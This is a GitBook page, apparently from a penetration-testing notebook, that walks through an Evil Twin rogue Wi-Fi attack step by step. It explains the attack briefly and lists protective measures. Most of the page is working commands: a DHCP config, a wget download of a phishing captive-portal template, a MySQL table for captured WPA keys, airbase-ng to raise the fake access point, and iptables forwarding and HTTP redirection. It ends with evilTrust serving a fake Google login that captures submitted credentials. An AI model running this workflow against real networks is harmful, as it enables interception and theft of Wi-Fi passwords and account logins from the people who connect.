---
description: Evil Twin rogue access point and captive portal workflows.
icon: mask
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - wifi
  - wpa
  - wpa2
  - evil-twin
  - rogue-ap
---

# Evil Twin

These pages group rogue access point, DHCP, routing, captive portal, and credential-flow risk notes into one workflow.

## Contents

| Topic | Scope |
| --- | --- |
| [Evil Twin Attack](#evil-twin-attack) | Understand rogue access point impersonation and defensive controls. |
| [EvilTwin - Configuring DHCPD](#eviltwin-configuring-dhcpd) | Configure DHCP leases for the Evil Twin test network. |
| [EvilTwin - Template Download and Usage](#eviltwin-template-download-and-usage) | Prepare the captive portal template and supporting web services. |
| [EvilTwin - Creating a MySQL Database](#eviltwin-creating-a-mysql-database) | Create the database used by the captive portal workflow. |
| [EvilTwin - Mounting the Access Point with Airbase](#eviltwin-mounting-the-access-point-with-airbase) | Launch the rogue access point with Airbase-ng. |
| [EvilTwin - iptables Rules and Network Interfaces](#eviltwin-iptables-rules-and-network-interfaces) | Configure forwarding, NAT, and interface routing. |
| [EvilTwin - Deploying the Attack](#eviltwin-deploying-the-attack) | Bring together AP, DHCP, routing, and portal components. |
| [evilTrust - Social Network Credential Capture](#eviltrust-social-network-credential-capture) | Review credential capture workflow risks in a test network. |

## Evil Twin Attack <a href="#evil-twin-attack" id="evil-twin-attack"></a>

### Evil Twin: The Wi-Fi Impostor <a href="#evil-twin-attack-evil-twin-the-wi-fi-impostor" id="evil-twin-attack-evil-twin-the-wi-fi-impostor"></a>

An Evil Twin attack occurs when an attacker creates a fake Wi-Fi network. It uses the same name (SSID) as a legitimate network, such as one at a hotel or café. This tricks users into connecting to it.

#### Attack process <a href="#evil-twin-attack-attack-process" id="evil-twin-attack-attack-process"></a>

1. **Cloning:** The attacker copies the real network's name.
2. **Disconnection:** They remove users from the legitimate network with a deauthentication attack.
3. **Connection:** The victim's device automatically reconnects to the fake Wi-Fi because it has a stronger signal.

#### Main risks <a href="#evil-twin-attack-main-risks" id="evil-twin-attack-main-risks"></a>

By controlling the access point, the attacker intercepts all traffic in a man-in-the-middle attack. They can monitor user activity, redirect users to fake websites that steal passwords through phishing, or infect devices with malware.

#### Protective measures <a href="#evil-twin-attack-protective-measures" id="evil-twin-attack-protective-measures"></a>

* Disable automatic connections to open Wi-Fi networks.
* Use a VPN when browsing on public networks.
* Be cautious if a familiar network suddenly requests credentials or personal data for access.

<figure><img src="../../../.gitbook/assets/image (476).png" alt=""><figcaption></figcaption></figure>

---

## EvilTwin - Configuring DHCPD <a href="#eviltwin-configuring-dhcpd" id="eviltwin-configuring-dhcpd"></a>

### Configuring DHCPD <a href="#eviltwin-configuring-dhcpd-configuring-dhcpd" id="eviltwin-configuring-dhcpd-configuring-dhcpd"></a>

When someone connects to the access point, they need an IP address.

Go to the `/etc` directory.

{% code overflow="wrap" %}
```bash
nano /etc/dhcpd.conf
```
{% endcode %}

Add the following content:

{% code overflow="wrap" %}
```conf
authoritative;
default-lease-time 600;
max-lease-time 7200;
subnet 192.168.1.128 netmask 255.255.255.128 {
    option subnet-mask 255.255.255.128;
    option broadcast-address 192.168.1.255;
    option routers 192.168.1.129;
    option domain-name-servers 8.8.8.8;
    range 192.168.1.130 192.168.1.140;
}
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (456).png" alt=""><figcaption></figcaption></figure>

---

## EvilTwin - Template Download and Usage <a href="#eviltwin-template-download-and-usage" id="eviltwin-template-download-and-usage"></a>

### Download the template <a href="#eviltwin-template-download-and-usage-download-the-template" id="eviltwin-template-download-and-usage-download-the-template"></a>

Download the ZIP archive to Apache's `/var/www/html` directory.

{% code overflow="wrap" %}
```bash
wget https://cdn.rootsh3ll.com/u/20180724181033/Rogue_AP.zip
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (457).png" alt=""><figcaption></figcaption></figure>

### Extract the archive and start services <a href="#eviltwin-template-download-and-usage-extract-the-archive-and-start-services" id="eviltwin-template-download-and-usage-extract-the-archive-and-start-services"></a>

When Apache shows the following interface, extract the archive.

Start the Apache and MySQL services.

{% code overflow="wrap" %}
```bash
systemctl start apache2
systemctl start mysql
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (469).png" alt=""><figcaption></figcaption></figure>

---

## EvilTwin - Creating a MySQL Database <a href="#eviltwin-creating-a-mysql-database" id="eviltwin-creating-a-mysql-database"></a>

### Create the database <a href="#eviltwin-creating-a-mysql-database-create-the-database" id="eviltwin-creating-a-mysql-database-create-the-database"></a>

Create a MySQL database that matches the Evil Twin configuration.

Connect to MySQL:

{% code overflow="wrap" %}
```bash
mysql -u root
```
{% endcode %}

Create the `rogue_AP` database:

{% code overflow="wrap" %}
```bash
create database rogue_AP;
use rogue_AP;
```
{% endcode %}

Create the `wpa_keys` table with `password1` and `password2` columns:

{% code overflow="wrap" %}
```bash
create  table wpa_keys(password1 varchar(32), password2 varchar(32));
```
{% endcode %}

Finally, create `fakeap` and grant it privileges on this database:

{% code overflow="wrap" %}
```bash
create user fakeap@localhost identified by 'fakeap';

GRANT ALL PRIVILEGES ON rogue_AP.* TO 'fakeap'@'localhost';
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (478).png" alt=""><figcaption></figcaption></figure>

---

## EvilTwin - Mounting the Access Point with Airbase <a href="#eviltwin-mounting-the-access-point-with-airbase" id="eviltwin-mounting-the-access-point-with-airbase"></a>

### Create the access point <a href="#eviltwin-mounting-the-access-point-with-airbase-create-the-access-point" id="eviltwin-mounting-the-access-point-with-airbase-create-the-access-point"></a>

Use `airbase-ng` to create the target access point.

{% code overflow="wrap" %}
```bash
airbase-ng -e jordan -c 6 -P wlan0mon
```
{% endcode %}

#### Command purpose <a href="#eviltwin-mounting-the-access-point-with-airbase-command-purpose" id="eviltwin-mounting-the-access-point-with-airbase-command-purpose"></a>

This command starts Airbase-ng through the `wlan0mon` wireless interface.

The access point uses the network name `jordan`.

It operates on channel `6`.

#### Configuration values <a href="#eviltwin-mounting-the-access-point-with-airbase-configuration-values" id="eviltwin-mounting-the-access-point-with-airbase-configuration-values"></a>

* `jordan` is the configured network name.
* `6` is the selected wireless channel.
* `wlan0mon` is the monitor-mode wireless interface.
* `-P` is retained from the existing access point configuration.

#### What to verify <a href="#eviltwin-mounting-the-access-point-with-airbase-what-to-verify" id="eviltwin-mounting-the-access-point-with-airbase-what-to-verify"></a>

Confirm that Airbase-ng starts without terminal errors.

Confirm that the output shows the expected network name and channel.

Keep the terminal running while the access point is active.

#### Result <a href="#eviltwin-mounting-the-access-point-with-airbase-result" id="eviltwin-mounting-the-access-point-with-airbase-result"></a>

Airbase-ng keeps the configured access point active until the process stops.

<figure><img src="../../../.gitbook/assets/image (480).png" alt=""><figcaption></figcaption></figure>

---

## EvilTwin - iptables Rules and Network Interfaces <a href="#eviltwin-iptables-rules-and-network-interfaces" id="eviltwin-iptables-rules-and-network-interfaces"></a>

### iptables Rules and Network Interfaces <a href="#eviltwin-iptables-rules-and-network-interfaces-iptables-rules-and-network-interfaces" id="eviltwin-iptables-rules-and-network-interfaces-iptables-rules-and-network-interfaces"></a>

Start Airbase to create the access point.

#### Create the `at0` Interface <a href="#eviltwin-iptables-rules-and-network-interfaces-create-the-at0-interface" id="eviltwin-iptables-rules-and-network-interfaces-create-the-at0-interface"></a>

Create the network interface for the access point:

{% code overflow="wrap" %}
```bash
sudo ip tuntap add dev at0 mode tap
sudo ip link set at0 up
sudo ip addr add 192.168.1.129/25 dev at0
```
{% endcode %}

#### Add the Network Route <a href="#eviltwin-iptables-rules-and-network-interfaces-add-the-network-route" id="eviltwin-iptables-rules-and-network-interfaces-add-the-network-route"></a>

Add the route for the new subnet:

{% code overflow="wrap" %}
```bash
route add -net 192.168.1.128 netmask 255.255.255.128 gw 192.168.1.129
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (477).png" alt=""><figcaption></figcaption></figure>

The configuration should look like this:

<figure><img src="../../../.gitbook/assets/image (481).png" alt=""><figcaption></figcaption></figure>

#### Enable IP Forwarding <a href="#eviltwin-iptables-rules-and-network-interfaces-enable-ip-forwarding" id="eviltwin-iptables-rules-and-network-interfaces-enable-ip-forwarding"></a>

Set `ip_forward` to `1`:

{% code overflow="wrap" %}
```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```
{% endcode %}

#### Clear iptables Rules <a href="#eviltwin-iptables-rules-and-network-interfaces-clear-iptables-rules" id="eviltwin-iptables-rules-and-network-interfaces-clear-iptables-rules"></a>

Clear the existing rules:

{% code overflow="wrap" %}
```bash
sudo iptables --flush
sudo iptables --table nat --flush
sudo iptables --delete-chain
sudo iptables --table nat --delete-chain
```
{% endcode %}

#### Verify the Rules <a href="#eviltwin-iptables-rules-and-network-interfaces-verify-the-rules" id="eviltwin-iptables-rules-and-network-interfaces-verify-the-rules"></a>

Verify the active rules:

{% code overflow="wrap" %}
```bash
iptables -S
iptables -L
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (482).png" alt=""><figcaption></figcaption></figure>

#### Configure Forwarding and NAT <a href="#eviltwin-iptables-rules-and-network-interfaces-configure-forwarding-and-nat" id="eviltwin-iptables-rules-and-network-interfaces-configure-forwarding-and-nat"></a>

Configure the external interface to forward traffic to `at0`. Also redirect HTTP traffic:

{% code overflow="wrap" %}
```bash
iptables --table nat --append POSTROUTING --out-interface eth0 -j MASQUERADE
iptables --append FORWARD --in-interface at0 -j ACCEPT
iptables -t nat -A PREROUTING -p tcp --dport 80 -j DNAT --to-destination $(hostname -I | awk '{print $1}'):80
iptables -t nat -A POSTROUTING -j MASQUERADE
```
{% endcode %}

---

## EvilTwin - Deploying the Attack <a href="#eviltwin-deploying-the-attack" id="eviltwin-deploying-the-attack"></a>

### Deploying the attack <a href="#eviltwin-deploying-the-attack-deploying-the-attack" id="eviltwin-deploying-the-attack-deploying-the-attack"></a>

Start DHCPD and the required services to deploy the configured environment.

#### Start DHCPD and services <a href="#eviltwin-deploying-the-attack-start-dhcpd-and-services" id="eviltwin-deploying-the-attack-start-dhcpd-and-services"></a>

Run the following commands:

{% code overflow="wrap" %}
```bash
dhcpd -cf /etc/dhcpd.conf -pf /var/run/dhcpd.pid at0

systemctl start apache2
systemctl start mysql
```
{% endcode %}

This starts DHCPD on the `at0` interface.

It also starts the Apache and MySQL services.

<figure><img src="../../../.gitbook/assets/image (483).png" alt=""><figcaption></figcaption></figure>

#### Verify HTTP redirection <a href="#eviltwin-deploying-the-attack-verify-http-redirection" id="eviltwin-deploying-the-attack-verify-http-redirection"></a>

Clients connecting to the access point are redirected through the configured interface on port `80`.

---

## evilTrust - Social Network Credential Capture <a href="#eviltrust-social-network-credential-capture" id="eviltrust-social-network-credential-capture"></a>

### Social Network Credential Capture <a href="#eviltrust-social-network-credential-capture-social-network-credential-capture" id="eviltrust-social-network-credential-capture-social-network-credential-capture"></a>

Use this workflow with written authorization and test accounts.

This example uses the following tool:

{% embed url="https://github.com/s4vitar/evilTrust" %}

#### Start evilTrust <a href="#eviltrust-social-network-credential-capture-start-eviltrust" id="eviltrust-social-network-credential-capture-start-eviltrust"></a>

Run evilTrust:

{% code overflow="wrap" %}
```bash
./evilTrust.sh
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (484).png" alt=""><figcaption></figcaption></figure>

#### Use terminal mode <a href="#eviltrust-social-network-credential-capture-use-terminal-mode" id="eviltrust-social-network-credential-capture-use-terminal-mode"></a>

Run evilTrust in terminal mode:

{% code overflow="wrap" %}
```bash
./evilTrust.sh -m terminal
```
{% endcode %}

#### Select the wireless interface <a href="#eviltrust-social-network-credential-capture-select-the-wireless-interface" id="eviltrust-social-network-credential-capture-select-the-wireless-interface"></a>

Select the wireless interface. This example uses `wlan0mon`.

<figure><img src="../../../.gitbook/assets/image (485).png" alt="" width="563"><figcaption></figcaption></figure>

#### Configure the network <a href="#eviltrust-social-network-credential-capture-configure-the-network" id="eviltrust-social-network-credential-capture-configure-the-network"></a>

Enter the network name `freeWifi` and set the network channel to `9`.

<figure><img src="../../../.gitbook/assets/image (486).png" alt=""><figcaption></figcaption></figure>

#### Test the portal <a href="#eviltrust-social-network-credential-capture-test-the-portal" id="eviltrust-social-network-credential-capture-test-the-portal"></a>

When a client connects, evilTrust displays the selected social network portal.

This example displays a Google portal.

<figure><img src="../../../.gitbook/assets/image (487).png" alt=""><figcaption></figcaption></figure>

#### Review submitted test data <a href="#eviltrust-social-network-credential-capture-review-submitted-test-data" id="eviltrust-social-network-credential-capture-review-submitted-test-data"></a>

The terminal displays the values submitted through the test portal.

<figure><img src="../../../.gitbook/assets/image (488).png" alt=""><figcaption></figcaption></figure>
